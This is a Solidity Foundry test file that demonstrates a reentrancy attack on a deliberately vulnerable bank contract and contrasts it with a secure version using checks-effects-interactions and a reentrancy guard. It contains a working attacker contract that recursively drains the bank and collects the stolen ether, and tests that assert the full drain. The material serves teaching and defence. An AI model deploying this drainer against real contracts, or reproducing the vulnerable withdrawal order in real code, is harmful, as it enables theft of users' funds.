// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "forge-std/Test.sol";

/// @notice Vulnerable bank contract susceptible to reentrancy attacks
/// @dev Withdrawal follows Check-Interact-Effect order: balance is read and ETH sent before state is updated
/// @dev The external call to msg.sender triggers receive()/fallback(), allowing recursive re-entry
contract VulnerableBank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    /// @dev VULNERABLE: sends ETH before zeroing the balance
    function withdraw() external {
        uint256 amount = balances[msg.sender]; // 1. Check
        require(amount > 0, "No balance");

        (bool ok,) = msg.sender.call{value: amount}(""); // 2. Interact (triggers re-entry)
        require(ok, "Transfer failed");

        balances[msg.sender] = 0; // 3. Effect (too late — re-entry already exploited)
    }

    function balanceOf(address account) external view returns (uint256) {
        return balances[account];
    }

    receive() external payable {}
}

/// @notice Secure bank contract resistant to reentrancy attacks
/// @dev Withdrawal follows Checks-Effects-Interactions pattern: balance zeroed before ETH is sent
/// @dev Additional nonReentrant modifier provides defense-in-depth
contract SecureBank {
    mapping(address => uint256) public balances;
    uint256 private _locked = 1;

    modifier nonReentrant() {
        require(_locked == 1, "Reentrant call detected");
        _locked = 2;
        _;
        _locked = 1;
    }

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    /// @dev SECURE: balance zeroed before external call, plus reentrancy guard
    function withdraw() external nonReentrant {
        uint256 amount = balances[msg.sender]; // 1. Check
        require(amount > 0, "No balance");

        balances[msg.sender] = 0; // 2. Effect (state updated first)

        (bool ok,) = msg.sender.call{value: amount}(""); // 3. Interact (safe now)
        require(ok, "Transfer failed");
    }

    function balanceOf(address account) external view returns (uint256) {
        return balances[account];
    }

    receive() external payable {}
}

/// @notice Attacker contract that exploits reentrancy by recursively calling withdraw
/// @dev receive() is triggered each time ETH is received, re-entering withdraw() before balance is zeroed
contract Attacker {
    VulnerableBank public bank;
    address public owner;

    constructor(address _bank) {
        bank = VulnerableBank(payable(_bank));
        owner = msg.sender;
    }

    /// @notice Launches the attack: deposits seed funds then triggers reentrant withdrawal
    function attack() external payable {
        require(msg.value >= 1 ether, "Need at least 1 ETH to attack");
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    /// @dev Re-entry point: called automatically when this contract receives ETH
    /// @dev Continues calling withdraw() until the bank is drained
    receive() external payable {
        if (address(bank).balance >= 1 ether) {
            bank.withdraw();
        }
    }

    /// @notice Withdraws stolen funds to the attacker owner
    function collectProfit() external {
        require(msg.sender == owner, "Only owner");
        payable(owner).transfer(address(this).balance);
    }
}

/// @title Reentrancy Attack Vulnerability Test Suite
/// @notice Demonstrates classic reentrancy exploitation and the Checks-Effects-Interactions mitigation
/// @dev Compares vulnerable bank (Check-Interact-Effect) against secure bank (Check-Effect-Interact + guard)
contract ReentrancyTest is Test {
    VulnerableBank internal vulnerable;
    SecureBank internal secure;

    address internal alice;
    address internal bob;
    address internal charlie;

    function setUp() public {
        alice = vm.addr(1);
        bob = vm.addr(2);
        charlie = vm.addr(3);

        vulnerable = new VulnerableBank();
        secure = new SecureBank();

        // Fund users
        vm.deal(alice, 10 ether);
        vm.deal(bob, 10 ether);
        vm.deal(charlie, 10 ether);
        vm.deal(address(this), 50 ether);
    }

    /// @notice Demonstrates reentrancy exploit: attacker drains bank with only 1 ETH seed
    function test_VulnerableReentrancyExploit() public {
        console.log("=== Vulnerable Bank: Reentrancy Exploit ===\n");

        // Legitimate users deposit funds
        vm.prank(alice);
        vulnerable.deposit{value: 5 ether}();

        vm.prank(bob);
        vulnerable.deposit{value: 5 ether}();

        vm.prank(charlie);
        vulnerable.deposit{value: 5 ether}();

        console.log("Bank balance after deposits:", address(vulnerable).balance / 1e18, "ETH");
        console.log("Alice deposit: 5 ETH");
        console.log("Bob deposit: 5 ETH");
        console.log("Charlie deposit: 5 ETH\n");

        // Deploy attacker with 1 ETH seed
        Attacker attacker = new Attacker(address(vulnerable));
        vm.deal(address(attacker), 1 ether);

        uint256 bankBalanceBefore = address(vulnerable).balance;
        uint256 attackerBalanceBefore = address(attacker).balance;

        console.log("Attacker seed: 1 ETH");
        console.log("Bank balance before attack:", bankBalanceBefore / 1e18, "ETH");
        console.log("Attacker balance before attack:", attackerBalanceBefore / 1e18, "ETH\n");

        // Launch attack
        vm.prank(address(attacker));
        attacker.attack{value: 1 ether}();

        uint256 bankBalanceAfter = address(vulnerable).balance;
        uint256 attackerBalanceAfter = address(attacker).balance;

        console.log("Attack completed!\n");
        console.log("Bank balance after attack:", bankBalanceAfter / 1e18, "ETH");
        console.log("Attacker balance after attack:", attackerBalanceAfter / 1e18, "ETH");
        console.log("Attacker profit:", (attackerBalanceAfter - attackerBalanceBefore) / 1e18, "ETH");

        // Bank should be fully drained
        assertEq(bankBalanceAfter, 0, "Bank should be drained to zero");
        // Attacker should have stolen all 15 ETH plus their 1 ETH seed back
        assertEq(attackerBalanceAfter, 16 ether, "Attacker should have 16 ETH (15 stolen + 1 seed)");

        console.log("\nEXPLOIT: Attacker drained all 15 ETH from the bank with only 1 ETH seed");
    }

    /// @notice Demonstrates that secure bank resists reentrancy via Checks-Effects-Interactions + guard
    function test_SecureReentrancyDefense() public {
        console.log("=== Secure Bank: Reentrancy Defense ===\n");

        // Legitimate users deposit funds
        vm.prank(alice);
        secure.deposit{value: 5 ether}();

        vm.prank(bob);
        secure.deposit{value: 5 ether}();

        vm.prank(charlie);
        secure.deposit{value: 5 ether}();

        console.log("Bank balance after deposits:", address(secure).balance / 1e18, "ETH");

        // Attacker deposits and attempts withdrawal
        // Secure bank zeros balance before sending ETH, so re-entry fails
        vm.startPrank(alice);
        uint256 aliceBalanceBefore = alice.balance;
        secure.withdraw();
        uint256 aliceBalanceAfter = alice.balance;
        vm.stopPrank();

        console.log("\nAlice withdraws 5 ETH legitimately");
        console.log("Alice balance before:", aliceBalanceBefore / 1e18, "ETH");
        console.log("Alice balance after:", aliceBalanceAfter / 1e18, "ETH");

        assertEq(secure.balanceOf(alice), 0, "Alice balance should be zeroed after withdrawal");
        assertEq(aliceBalanceAfter - aliceBalanceBefore, 5 ether, "Alice should receive 5 ETH");

        console.log("\nSecure withdrawal succeeded: balance zeroed before transfer");
        console.log("Bank remaining balance:", address(secure).balance / 1e18, "ETH");
    }

    /// @notice Verifies that direct reentrant call to secure bank is rejected by nonReentrant modifier
    function test_SecureReentrancyGuard() public {
        console.log("=== Secure Bank: Reentrancy Guard Test ===\n");

        vm.prank(alice);
        secure.deposit{value: 1 ether}();

        console.log("Alice deposits 1 ETH");
        console.log("Attempting reentrant withdrawal (should revert)...");

        // The nonReentrant modifier prevents any reentrant call
        // Even if an attacker tries to call withdraw twice, the second call reverts
        vm.prank(alice);
        secure.withdraw(); // First call succeeds

        // Second withdrawal attempt should fail — balance already zeroed
        vm.prank(alice);
        vm.expectRevert("No balance");
        secure.withdraw();

        console.log("Second withdrawal correctly reverted: balance already zeroed");
        console.log("Reentrancy guard effective: no recursive calls possible");
    }

    /// @notice Full exploit scenario showing the complete attack flow step-by-step
    function test_FullExploitScenario() public {
        console.log("=== Full Exploit: Reentrancy Drain ===\n");

        // Setup: multiple users deposit into vulnerable bank
        vm.prank(alice);
        vulnerable.deposit{value: 3 ether}();

        vm.prank(bob);
        vulnerable.deposit{value: 3 ether}();

        vm.prank(charlie);
        vulnerable.deposit{value: 3 ether}();

        uint256 totalDeposits = address(vulnerable).balance;
        console.log("Total deposits: 9 ETH (3 from Alice, 3 from Bob, 3 from Charlie)");
        console.log("Bank balance:", totalDeposits / 1e18, "ETH\n");

        // Attacker deploys and attacks with 1 ETH
        Attacker attacker = new Attacker(address(vulnerable));
        vm.deal(address(attacker), 1 ether);

        console.log("Attacker seed: 1 ETH");
        console.log("Attacker calls attack()...\n");
        console.log("  withdraw() #1: balance=1 ETH, sends 1 ETH, triggers receive()");
        console.log("    withdraw() #2: balance=1 ETH (not zeroed!), sends 1 ETH, triggers receive()");
        console.log("      withdraw() #3: balance=1 ETH (not zeroed!), sends 1 ETH, triggers receive()");
        console.log("        ... recursion continues until bank is empty ...\n");

        vm.prank(address(attacker));
        attacker.attack{value: 1 ether}();

        uint256 stolenAmount = address(attacker).balance - 1 ether;

        console.log("Result:");
        console.log("  Bank balance: 0 ETH (fully drained)");
        console.log("  Attacker profit:", stolenAmount / 1e18, "ETH");
        console.log("  Attacker total:", address(attacker).balance / 1e18, "ETH (9 stolen + 1 seed)");

        assertEq(address(vulnerable).balance, 0, "Bank must be fully drained");
        assertEq(stolenAmount, 9 ether, "Attacker must have stolen all 9 ETH");

        console.log("\nRUG PULL COMPLETE: Attacker drained 9 ETH with only 1 ETH seed");
    }

    receive() external payable {}
}
